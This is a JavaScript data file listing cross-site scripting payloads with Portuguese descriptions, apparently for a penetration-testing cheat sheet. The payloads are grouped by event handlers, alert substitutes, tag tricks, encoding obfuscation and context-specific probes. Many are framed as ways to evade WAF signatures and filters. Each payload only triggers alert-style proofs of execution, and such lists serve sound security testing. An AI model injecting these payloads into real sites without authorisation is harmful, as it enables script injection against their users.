const PAYLOADS = [
  {
    category: "Eventos",
    groups: [
      {
        title: "Substituindo onclick / onload",
        items: [
          { code: '<a onmouseover="alert(1)">Hover me</a>', desc: "onmouseover — requer hover do usuário" },
          { code: '<a onmouseenter="alert(1)">Hover me</a>', desc: "onmouseenter — alternativa menos assinada" },
          { code: '<input onfocus="alert(1)" autofocus>', desc: "onfocus + autofocus — dispara sem interação" },
          { code: '<input onblur="alert(1)" autofocus><input autofocus>', desc: "onblur — dispara ao perder o foco" },
          { code: '<img src=x onerror=alert(1)>', desc: "onerror — clássico, recurso falha ao carregar" },
          { code: '<video><source onerror=alert(1)>', desc: "onerror em <source> de vídeo" },
          { code: '<details open ontoggle=alert(1)>', desc: "ontoggle — dispara ao abrir <details>" },
          { code: '<div onscroll=alert(1) style="overflow:scroll;height:50px">scroll</div>', desc: "onscroll — dispara com rolagem" },
          { code: '<marquee onstart=alert(1)>x</marquee>', desc: "onstart — dispara automaticamente" },
          { code: '<body onpageshow=alert(1)>', desc: "onpageshow — dispara no carregamento" },
          { code: '<input oninvalid=alert(1) required><input type=submit>', desc: "oninvalid — validação de formulário" },
        ]
      }
    ]
  },
  {
    category: "Funções",
    groups: [
      {
        title: "Substituindo alert()",
        items: [
          { code: '<img src=x onerror=prompt(1)>', desc: "prompt() — alternativa ao alert" },
          { code: '<img src=x onerror=confirm(1)>', desc: "confirm() — alternativa ao alert" },
          { code: '<img src=x onerror=print()>', desc: "print() — abre diálogo de impressão" },
          { code: "<img src=x onerror=eval(atob('YWxlcnQoMSk='))>", desc: "eval + Base64 (atob) — esconde o comando" },
          { code: "<img src=x onerror=setTimeout('alert(1)',1)>", desc: "setTimeout — execução via string" },
          { code: '<img src=x onerror=window["al"+"ert"](1)>', desc: "concatenação de string — quebra a assinatura" },
          { code: '<img src=x onerror=top[8680439..toString(30)](1)>', desc: "alert via toString(30) — ofuscação avançada" },
          { code: '<img src=x onerror=alert`1`>', desc: "template literal — sem parênteses" },
          { code: '<img src=x onerror=self["ale"+"rt"](document.domain)>', desc: "concatenação + exfiltra leve do domínio" },
        ]
      }
    ]
  },
  {
    category: "Tags",
    groups: [
      {
        title: "Substituindo <script>",
        items: [
          { code: '<svg onload=alert(1)>', desc: "SVG onload — muito eficaz contra WAFs" },
          { code: '<svg/onload=alert(1)>', desc: "SVG com slash — bypass de parser simples" },
          { code: '<svg><script>alert(1)</script></svg>', desc: "script dentro de SVG — contexto diferente" },
          { code: '<iframe src="javascript:alert(1)"></iframe>', desc: "iframe com pseudo-protocolo javascript:" },
          { code: '<object data="javascript:alert(1)">', desc: "object data javascript:" },
          { code: '<embed src="javascript:alert(1)">', desc: "embed src javascript:" },
          { code: '<math><mtext><table><mglyph><svg><mtext><script>alert(1)</script>', desc: "mutation XSS via namespace math/svg" },
          { code: '<a href="javascript:alert(1)">click</a>', desc: "href javascript: — requer clique" },
        ]
      }
    ]
  },
  {
    category: "Ofuscação",
    groups: [
      {
        title: "Encoding e sintaxe",
        items: [
          { code: '&lt;img src=x onerror=alert(1)&gt;', desc: "HTML entities — testa decodificação do servidor" },
          { code: '%253Cscript%253Ealert(1)%253C/script%253E', desc: "double URL encoding — decodificação dupla" },
          { code: '%3Cimg%20src=x%20onerror=alert(1)%3E', desc: "URL encoding simples" },
          { code: '<img src=x onerror=ale\\u0072t(1)>', desc: "unicode escape em nome de função" },
          { code: '<IMG SRC=x OnErRoR=alert(1)>', desc: "case randomizado — bypass de regex case-sensitive" },
          { code: '<img/src=x/onerror=alert(1)>', desc: "slash no lugar de espaços" },
          { code: '<img\nsrc=x\nonerror=alert(1)>', desc: "newlines no lugar de espaços" },
          { code: '<svg onload\n=\nalert(1)>', desc: "quebras de linha ao redor do =" },
          { code: '&#60;img src=x onerror=alert(1)&#62;', desc: "entidades numéricas para < e >" },
          { code: "<img src=x onerror=Function('ale'+'rt(1)')()>", desc: "Function constructor + concatenação" },
          { code: "<img src=x onerror=location='javascript:alert(1)'>", desc: "location redirect para javascript:" },
        ]
      }
    ]
  },
  {
    category: "Low Profile",
    groups: [
      {
        title: "Testes discretos por contexto",
        items: [
          { code: '" onmouseover="confirm(1)', desc: "contexto de atributo (dentro de tag)" },
          { code: "' onmouseover='confirm(1)", desc: "atributo com aspas simples" },
          { code: '<img src=x onerror=prompt(1)>', desc: "contexto HTML — injeção de tags" },
          { code: '<svg/onload=alert(1)>', desc: "contexto SVG — bypass moderno" },
          { code: "'-alert(1)-'", desc: "contexto DOM/JS — quebra de string" },
          { code: '${alert(1)}', desc: "template injection (AngularJS/template engines)" },
          { code: '{{constructor.constructor("alert(1)")()}}', desc: "sandbox escape AngularJS" },
          { code: 'javascript:alert(1)', desc: "parâmetro que vira href/action" },
        ]
      }
    ]
  }
];
